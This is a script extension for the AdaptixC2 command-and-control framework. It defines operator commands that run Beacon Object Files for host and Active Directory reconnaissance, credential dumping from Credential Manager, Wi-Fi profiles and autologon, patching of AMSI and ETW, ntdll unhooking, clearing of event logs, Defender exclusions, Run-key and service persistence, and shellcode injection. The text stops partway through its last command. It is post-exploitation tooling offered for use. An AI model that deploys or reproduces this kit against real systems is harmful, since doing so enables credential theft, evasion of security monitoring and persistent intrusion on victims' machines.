/*
 * AdaptixBOFKit - AdaptixC2 AxScript extension
 *
 * Load this file from the client: Main menu -> AxScript -> Script manager
 * -> Context menu -> Load new -> AdaptixBOFKit.axs
 *
 * The BOF objects are expected in ./_bin/<name>.<arch>.o next to this file.
 */

var metadata = {
    name: "AdaptixBOFKit",
    description: "Recon, AD, credential, evasion, persistence and utility BOFs",
    store: true
};

function bof_path(id, name) {
    return ax.script_dir() + "_bin/" + name + "." + ax.arch(id) + ".o";
}

/* ------------------------------------------------------------------ */
/* Recon / situational awareness                                       */
/* ------------------------------------------------------------------ */

var cmd_whoami = ax.create_command("bof-whoami", "Show user, SID, groups and token privileges", "bof-whoami");
cmd_whoami.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "whoami")}"`, "BOF: whoami");
});

var cmd_env = ax.create_command("bof-env", "List process environment variables", "bof-env");
cmd_env.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "env")}"`, "BOF: env");
});

var cmd_ipconfig = ax.create_command("bof-ipconfig", "Show IPv4 adapters, gateways and DNS servers", "bof-ipconfig");
cmd_ipconfig.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "ipconfig")}"`, "BOF: ipconfig");
});

var cmd_arp = ax.create_command("bof-arp", "Dump the ARP table", "bof-arp");
cmd_arp.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "arp")}"`, "BOF: arp");
});

var cmd_netstat = ax.create_command("bof-netstat", "Show TCP and UDP endpoints", "bof-netstat");
cmd_netstat.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netstat")}"`, "BOF: netstat");
});

var cmd_netconn = ax.create_command("bof-netconn", "TCP/UDP endpoints with the owning PID and process", "bof-netconn");
cmd_netconn.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netconn")}"`, "BOF: netconn");
});

var cmd_routeprint = ax.create_command("bof-routeprint", "Show the IPv4 routing table", "bof-routeprint");
cmd_routeprint.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "routeprint")}"`, "BOF: routeprint");
});

var cmd_uptime = ax.create_command("bof-uptime", "Show boot time and system uptime", "bof-uptime");
cmd_uptime.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "uptime")}"`, "BOF: uptime");
});

var cmd_listpipes = ax.create_command("bof-listpipes", "List named pipes", "bof-listpipes");
cmd_listpipes.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "listpipes")}"`, "BOF: listpipes");
});

var cmd_drives = ax.create_command("bof-drives", "List logical drives with type and free space", "bof-drives");
cmd_drives.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "drives")}"`, "BOF: drives");
});

var cmd_locale = ax.create_command("bof-locale", "Show system and user locale information", "bof-locale");
cmd_locale.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "locale")}"`, "BOF: locale");
});

var cmd_resources = ax.create_command("bof-resources", "Show memory, CPU and disk resources", "bof-resources");
cmd_resources.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "resources")}"`, "BOF: resources");
});

var cmd_windowlist = ax.create_command("bof-windowlist", "List visible windows and their PIDs", "bof-windowlist");
cmd_windowlist.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "windowlist")}"`, "BOF: windowlist");
});

var cmd_listmods = ax.create_command("bof-listmods", "List modules loaded in a process (0 = current)", "bof-listmods 1234");
cmd_listmods.addArgInt("pid", "Process ID (0 = current process)", 0);
cmd_listmods.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int", [parsed_json["pid"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "listmods")}" ${params}`, "BOF: listmods");
});

var cmd_sessions = ax.create_command("bof-sessions", "Enumerate local and RDP sessions", "bof-sessions");
cmd_sessions.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "sessions")}"`, "BOF: sessions");
});

var cmd_dir = ax.create_command("bof-dir", "List a directory, optionally recursively", "bof-dir C:\\Windows /s");
cmd_dir.addArgString("directory", "Directory to list", ".\\");
cmd_dir.addArgBool("/s", "Recurse into subdirectories");
cmd_dir.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("wstr,int", [parsed_json["directory"], parsed_json["/s"] ? 1 : 0]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "dir")}" ${params}`, "BOF: dir");
});

var cmd_proclist = ax.create_command("bof-proclist", "List processes with PID, PPID and image path", "bof-proclist");
cmd_proclist.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "proclist")}"`, "BOF: proclist");
});

var cmd_tasklist = ax.create_command("bof-tasklist", "Process list with full command lines", "bof-tasklist svchost");
cmd_tasklist.addArgString("filter", "Substring filter on image or command line", "");
cmd_tasklist.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["filter"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "tasklist")}" ${params}`, "BOF: tasklist");
});

var cmd_services = ax.create_command("bof-services", "Enumerate Win32 services", "bof-services");
cmd_services.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "services")}"`, "BOF: services");
});

var cmd_drivers = ax.create_command("bof-drivers", "Enumerate kernel drivers registered with SCM", "bof-drivers");
cmd_drivers.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "drivers")}"`, "BOF: drivers");
});

var cmd_driversigs = ax.create_command("bof-driversigs", "Kernel drivers with Authenticode signature status", "bof-driversigs");
cmd_driversigs.addArgString("filter", "Substring filter on service name or image path", "");
cmd_driversigs.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["filter"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "driversigs")}" ${params}`, "BOF: driversigs");
});

var cmd_wmi_query = ax.create_command("bof-wmi_query", "Run a WQL query against ROOT\\CIMV2", "bof-wmi_query \"SELECT ProcessId,Name,CommandLine FROM Win32_Process\"");
cmd_wmi_query.addArgString("query", true, "WQL query");
cmd_wmi_query.addArgString("properties", "Comma-separated property names (empty = all)", "");
cmd_wmi_query.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["query"], parsed_json["properties"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wmi_query")}" ${params}`, "BOF: wmi_query");
});

var cmd_msi_search = ax.create_command("bof-msi-search", "Installed MSI products with version and install path", "bof-msi-search chrome");
cmd_msi_search.addArgString("keyword", "Case-insensitive filter on name, publisher or path", "");
cmd_msi_search.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["keyword"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "msi-search")}" ${params}`, "BOF: msi-search");
});

/* ------------------------------------------------------------------ */
/* Network                                                             */
/* ------------------------------------------------------------------ */

var cmd_portscan = ax.create_command("bof-portscan", "TCP connect scan of an IPv4 host", "bof-portscan 192.168.1.10 22,80,443,445,3389");
cmd_portscan.addArgString("target", true, "Target IPv4 address");
cmd_portscan.addArgString("ports", true, "Ports: 80 or 80,443,22-25");
cmd_portscan.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["target"], parsed_json["ports"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "portscan")}" ${params}`, "BOF: portscan");
});

var cmd_nslookup = ax.create_command("bof-nslookup", "Query DNS records", "bof-nslookup example.com -t A -s 8.8.8.8");
cmd_nslookup.addArgString("domain", true, "Name to resolve");
cmd_nslookup.addArgFlagString("-t", "type", "Record type: A, AAAA, CNAME, MX, NS, PTR, TXT, SRV, SOA, ANY", "A");
cmd_nslookup.addArgFlagString("-s", "server", "DNS server (default: system resolver)", "");
cmd_nslookup.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["domain"], parsed_json["type"], parsed_json["server"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "nslookup")}" ${params}`, "BOF: nslookup");
});

var cmd_netshares = ax.create_command("bof-netshares", "Enumerate SMB shares on a host", "bof-netshares 192.168.1.10");
cmd_netshares.addArgString("host", "Hostname or IP (empty = localhost)", "");
cmd_netshares.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["host"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netshares")}" ${params}`, "BOF: netshares");
});

var cmd_netview = ax.create_command("bof-netview", "List computers visible in a domain", "bof-netview CORP.LOCAL");
cmd_netview.addArgString("domain", "Domain name (empty = current domain)", "");
cmd_netview.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netview")}" ${params}`, "BOF: netview");
});

var cmd_netuse = ax.create_command("bof-netuse", "Map a remote SMB share", "bof-netuse \\\\192.168.1.10\\C$ CORP\\user password");
cmd_netuse.addArgString("share", true, "UNC path, e.g. \\\\host\\share");
cmd_netuse.addArgString("user", "Username", "");
cmd_netuse.addArgString("password", "Password", "");
cmd_netuse.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["share"], parsed_json["user"], parsed_json["password"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netuse")}" ${params}`, "BOF: netuse");
});

var cmd_netuse_list = ax.create_command("bof-netuse-list", "List mapped network resources", "bof-netuse-list");
cmd_netuse_list.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netuse-list")}"`, "BOF: netuse-list");
});

var cmd_nettime = ax.create_command("bof-nettime", "Read the clock of a remote machine", "bof-nettime 192.168.1.10");
cmd_nettime.addArgString("host", "Hostname or IP (empty = local)", "");
cmd_nettime.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["host"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "nettime")}" ${params}`, "BOF: nettime");
});

var cmd_netloggedon = ax.create_command("bof-netloggedon", "Enumerate users logged on to a machine", "bof-netloggedon 192.168.1.10");
cmd_netloggedon.addArgString("host", "Hostname or IP (empty = local)", "");
cmd_netloggedon.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["host"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netloggedon")}" ${params}`, "BOF: netloggedon");
});

var cmd_netsession = ax.create_command("bof-netsession", "Enumerate SMB sessions on a machine", "bof-netsession 192.168.1.10");
cmd_netsession.addArgString("host", "Hostname or IP (empty = local)", "");
cmd_netsession.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["host"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netsession")}" ${params}`, "BOF: netsession");
});

/* ------------------------------------------------------------------ */
/* Active Directory / accounts                                         */
/* ------------------------------------------------------------------ */

var cmd_netuser = ax.create_command("bof-netuser", "Show detailed user account information", "bof-netuser administrator CORP");
cmd_netuser.addArgString("user", true, "Username");
cmd_netuser.addArgString("domain", "Domain or server (empty = local)", "");
cmd_netuser.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["user"], parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netuser")}" ${params}`, "BOF: netuser");
});

var cmd_netlocalgroups = ax.create_command("bof-netlocalgroups", "Enumerate local groups", "bof-netlocalgroups 192.168.1.10");
cmd_netlocalgroups.addArgString("host", "Hostname or IP (empty = local)", "");
cmd_netlocalgroups.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["host"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netlocalgroups")}" ${params}`, "BOF: netlocalgroups");
});

var cmd_netlocalgroupmembers = ax.create_command("bof-netlocalgroupmembers", "Enumerate members of a local group", "bof-netlocalgroupmembers Administrators 192.168.1.10");
cmd_netlocalgroupmembers.addArgString("group", true, "Local group name");
cmd_netlocalgroupmembers.addArgString("host", "Hostname or IP (empty = local)", "");
cmd_netlocalgroupmembers.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["group"], parsed_json["host"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netlocalgroupmembers")}" ${params}`, "BOF: netlocalgroupmembers");
});

var cmd_domaingroups = ax.create_command("bof-domaingroups", "Enumerate domain global groups", "bof-domaingroups CORP");
cmd_domaingroups.addArgString("domain", "Domain name (empty = current)", "");
cmd_domaingroups.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "domaingroups")}" ${params}`, "BOF: domaingroups");
});

var cmd_netgroupmembers = ax.create_command("bof-netgroupmembers", "Enumerate members of a domain global group", "bof-netgroupmembers Domain Admins CORP");
cmd_netgroupmembers.addArgString("group", true, "Group name");
cmd_netgroupmembers.addArgString("domain", "Domain name (empty = current)", "");
cmd_netgroupmembers.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["group"], parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netgroupmembers")}" ${params}`, "BOF: netgroupmembers");
});

var cmd_passwordpolicy = ax.create_command("bof-passwordpolicy", "Show password and lockout policy", "bof-passwordpolicy CORP");
cmd_passwordpolicy.addArgString("domain", "Domain name (empty = local)", "");
cmd_passwordpolicy.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "passwordpolicy")}" ${params}`, "BOF: passwordpolicy");
});

var cmd_domaininfo = ax.create_command("bof-domaininfo", "Show join status, FQDN and domain controller", "bof-domaininfo");
cmd_domaininfo.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "domaininfo")}"`, "BOF: domaininfo");
});

/* ------------------------------------------------------------------ */
/* Credentials                                                         */
/* ------------------------------------------------------------------ */

var cmd_credman = ax.create_command("bof-credman", "Dump Windows Credential Manager entries", "bof-credman");
cmd_credman.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "credman")}"`, "BOF: credman");
});

var cmd_wifi = ax.create_command("bof-wifi", "List wireless profiles and recover plaintext keys", "bof-wifi");
cmd_wifi.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wifi")}"`, "BOF: wifi");
});

var cmd_autologon = ax.create_command("bof-autologon", "Read Winlogon autologon credentials from the registry", "bof-autologon");
cmd_autologon.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "autologon")}"`, "BOF: autologon");
});

/* ------------------------------------------------------------------ */
/* Privilege / evasion                                                 */
/* ------------------------------------------------------------------ */

var cmd_tokenpriv = ax.create_command("bof-tokenpriv", "List token privileges or enable one", "bof-tokenpriv SeDebugPrivilege");
cmd_tokenpriv.addArgString("privilege", "Privilege to enable (empty = list all)", "");
cmd_tokenpriv.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["privilege"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "tokenpriv")}" ${params}`, "BOF: tokenpriv");
});

var cmd_uacstatus = ax.create_command("bof-uacstatus", "Inspect UAC registry configuration", "bof-uacstatus");
cmd_uacstatus.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "uacstatus")}"`, "BOF: uacstatus");
});

var cmd_unhook = ax.create_command("bof-unhook", "Restore ntdll executable sections from disk", "bof-unhook");
cmd_unhook.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "unhook")}"`, "BOF: unhook");
});

var cmd_etwpatch = ax.create_command("bof-etwpatch", "Patch ntdll!EtwEventWrite", "bof-etwpatch");
cmd_etwpatch.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "etwpatch")}"`, "BOF: etwpatch");
});

var cmd_amsipatch = ax.create_command("bof-amsipatch", "Patch amsi!AmsiScanBuffer", "bof-amsipatch");
cmd_amsipatch.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "amsipatch")}"`, "BOF: amsipatch");
});

var cmd_hidefile = ax.create_command("bof-hidefile", "Mark a file or directory hidden + system", "bof-hidefile C:\\Temp\\payload.exe");
cmd_hidefile.addArgString("path", true, "File or directory path");
cmd_hidefile.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["path"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "hidefile")}" ${params}`, "BOF: hidefile");
});

var cmd_cleareventlog = ax.create_command("bof-cleareventlog", "Clear Application, System and Security logs", "bof-cleareventlog");
cmd_cleareventlog.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "cleareventlog")}"`, "BOF: cleareventlog");
});

var cmd_addexclusion = ax.create_command("bof-add-exclusion", "Add a Microsoft Defender path exclusion", "bof-add-exclusion C:\\Temp");
cmd_addexclusion.addArgString("path", true, "Path to exclude");
cmd_addexclusion.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["path"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "add-exclusion")}" ${params}`, "BOF: add-exclusion");
});

/* ------------------------------------------------------------------ */
/* Registry / persistence                                              */
/* ------------------------------------------------------------------ */

var cmd_regquery = ax.create_command("bof-regquery", "Query a registry key or value", "bof-regquery HKLM SOFTWARE\\Microsoft\\Windows\\CurrentVersion Run");
cmd_regquery.addArgString("hive", true, "HKLM, HKCU, HKCR, HKU or HKCC");
cmd_regquery.addArgString("path", true, "Key path");
cmd_regquery.addArgString("value", "Value name (empty = enumerate values)", "");
cmd_regquery.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["hive"], parsed_json["path"], parsed_json["value"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "regquery")}" ${params}`, "BOF: regquery");
});

var cmd_regset = ax.create_command("bof-regset", "Create or set a REG_SZ registry value", "bof-regset HKCU Software\\Test value data");
cmd_regset.addArgString("hive", true, "HKLM, HKCU, HKCR, HKU or HKCC");
cmd_regset.addArgString("path", true, "Key path");
cmd_regset.addArgString("value", true, "Value name");
cmd_regset.addArgString("data", true, "String data");
cmd_regset.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr", [parsed_json["hive"], parsed_json["path"], parsed_json["value"], parsed_json["data"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "regset")}" ${params}`, "BOF: regset");
});

var cmd_regdelete = ax.create_command("bof-regdelete", "Delete a registry value or empty key", "bof-regdelete HKCU Software\\Test value");
cmd_regdelete.addArgString("hive", true, "HKLM, HKCU, HKCR, HKU or HKCC");
cmd_regdelete.addArgString("path", true, "Key path");
cmd_regdelete.addArgString("value", "Value name (empty = delete key)", "");
cmd_regdelete.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["hive"], parsed_json["path"], parsed_json["value"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "regdelete")}" ${params}`, "BOF: regdelete");
});

var cmd_runkey = ax.create_command("bof-runkey", "Add HKCU Run key persistence", "bof-runkey Updater C:\\Users\\Public\\updater.exe");
cmd_runkey.addArgString("name", true, "Value name");
cmd_runkey.addArgString("command", true, "Command to run at logon");
cmd_runkey.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["name"], parsed_json["command"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "runkey")}" ${params}`, "BOF: runkey");
});

var cmd_svccreate = ax.create_command("bof-svc-create", "Create and start a Windows service", "bof-svc-create Updater C:\\Users\\Public\\updater.exe");
cmd_svccreate.addArgString("name", true, "Service name");
cmd_svccreate.addArgString("path", true, "Binary path");
cmd_svccreate.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["name"], parsed_json["path"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "svc-create")}" ${params}`, "BOF: svc-create");
});

var cmd_svcdelete = ax.create_command("bof-svc-delete", "Delete a Windows service", "bof-svc-delete Updater");
cmd_svcdelete.addArgString("name", true, "Service name");
cmd_svcdelete.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["name"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "svc-delete")}" ${params}`, "BOF: svc-delete");
});

/* ------------------------------------------------------------------ */
/* Execution / post exploitation                                       */
/* ------------------------------------------------------------------ */

var cmd_inject = ax.create_command("bof-inject", "Inject raw shellcode from a local file", "bof-inject 1234 C:\\Temp\\payload.bin");
cmd_inject.addArgInt("pid", true, "Target process ID");
cmd_inject.addArgString("path", true, "Local shellcode file on the target");
cmd_inject.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int,cstr", [parsed_json["pid"], parsed_json["path"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "inject")}" ${params}`, "BOF: inject");
});

var cmd_hashfile = ax.create_command("bof-hashfile", "Hash a file (MD5, SHA1 or SHA256)", "bof-hashfile C:\\Windows\\System32\\ntdll.dll -a sha256");
cmd_hashfile.addArgString("path", true, "File path");
cmd_hashfile.addArgFlagString("-a", "algo", "Algorithm: md5, sha1 or sha256", "sha256");
cmd_hashfile.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["path"], parsed_json["algo"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "hashfile")}" ${params}`, "BOF: hashfile");
});

var cmd_download = ax.create_command("bof-download", "Download a file via AxDownloadMemory (built-in download is chunked and preferred)", "bof-download C:\\Temp\\output.txt");
cmd_download.addArgString("path", true, "Remote file path");
cmd_download.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["path"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "download")}" ${params}`, "BOF: download");
});

/* ------------------------------------------------------------------ */
/* Extended catalog coverage                                           */
/* ------------------------------------------------------------------ */

var cmd_useridletime = ax.create_command("bof-useridletime", "Seconds since the last user input in this session", "bof-useridletime");
cmd_useridletime.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "useridletime")}"`, "BOF: useridletime");
});

var cmd_sessioninfo = ax.create_command("bof-sessioninfo", "Current logon session details from LSA", "bof-sessioninfo");
cmd_sessioninfo.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "sessioninfo")}"`, "BOF: sessioninfo");
});

var cmd_regqueryrec = ax.create_command("bof-regqueryrec", "Recursively dump a registry key", "bof-regqueryrec HKLM SOFTWARE\\Microsoft\\Windows\\CurrentVersion 2");
cmd_regqueryrec.addArgString("hive", true, "Hive: HKLM, HKCU, HKU, HKCR, HKCC");
cmd_regqueryrec.addArgString("path", true, "Key path");
cmd_regqueryrec.addArgInt("depth", "Maximum recursion depth", 3);
cmd_regqueryrec.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,int", [parsed_json["hive"], parsed_json["path"], parsed_json["depth"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "regqueryrec")}" ${params}`, "BOF: regqueryrec");
});

var cmd_auditpol = ax.create_command("bof-auditpol", "Show advanced audit policy subcategories", "bof-auditpol");
cmd_auditpol.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "auditpol")}"`, "BOF: auditpol");
});

var cmd_findmodule = ax.create_command("bof-findmodule", "Find processes that have a DLL loaded", "bof-findmodule csagent.dll");
cmd_findmodule.addArgString("module", true, "Module name or path substring");
cmd_findmodule.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["module"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "findmodule")}" ${params}`, "BOF: findmodule");
});

var cmd_filterdrivers = ax.create_command("bof-filterdrivers", "List filesystem minifilter drivers", "bof-filterdrivers");
cmd_filterdrivers.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "filterdrivers")}"`, "BOF: filterdrivers");
});

var cmd_scenum = ax.create_command("bof-scenum", "Service details or a full service table", "bof-scenum WinDefend");
cmd_scenum.addArgString("service", "Service name (empty = list all)", "");
cmd_scenum.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["service"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "scenum")}" ${params}`, "BOF: scenum");
});

var cmd_regsession = ax.create_command("bof-regsession", "Loaded user hives from HKEY_USERS", "bof-regsession");
cmd_regsession.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "regsession")}"`, "BOF: regsession");
});

var cmd_edrrecon = ax.create_command("bof-edrrecon", "Match services/drivers against known EDR and AV names", "bof-edrrecon");
cmd_edrrecon.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "edrrecon")}"`, "BOF: edrrecon");
});

var cmd_enumsysmon = ax.create_command("bof-enumsysmon", "Detect Sysmon service, driver and configuration", "bof-enumsysmon");
cmd_enumsysmon.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "enumsysmon")}"`, "BOF: enumsysmon");
});

var cmd_enumwebclient = ax.create_command("bof-enumwebclient", "Check the WebClient (WebDAV) service", "bof-enumwebclient 192.168.1.10");
cmd_enumwebclient.addArgString("host", "Hostname or IP (empty = local)", "");
cmd_enumwebclient.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["host"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "enumwebclient")}" ${params}`, "BOF: enumwebclient");
});

var cmd_whereami = ax.create_command("bof-whereami", "OPSEC-safe process/session context", "bof-whereami");
cmd_whereami.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "whereami")}"`, "BOF: whereami");
});

var cmd_enumrwx = ax.create_command("bof-enumrwx", "List RWX memory regions in a process", "bof-enumrwx 1234");
cmd_enumrwx.addArgInt("pid", "Process ID (0 = current process)", 0);
cmd_enumrwx.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("int", [parsed_json["pid"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "enumrwx")}" ${params}`, "BOF: enumrwx");
});

var cmd_vulndrivers = ax.create_command("bof-vulndrivers", "Flag installed drivers with known-vulnerable names", "bof-vulndrivers");
cmd_vulndrivers.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "vulndrivers")}"`, "BOF: vulndrivers");
});

var cmd_enumdotnet = ax.create_command("bof-enumdotnet", "Processes with the CLR loaded", "bof-enumdotnet");
cmd_enumdotnet.setPreHook(function (id, cmdline) {
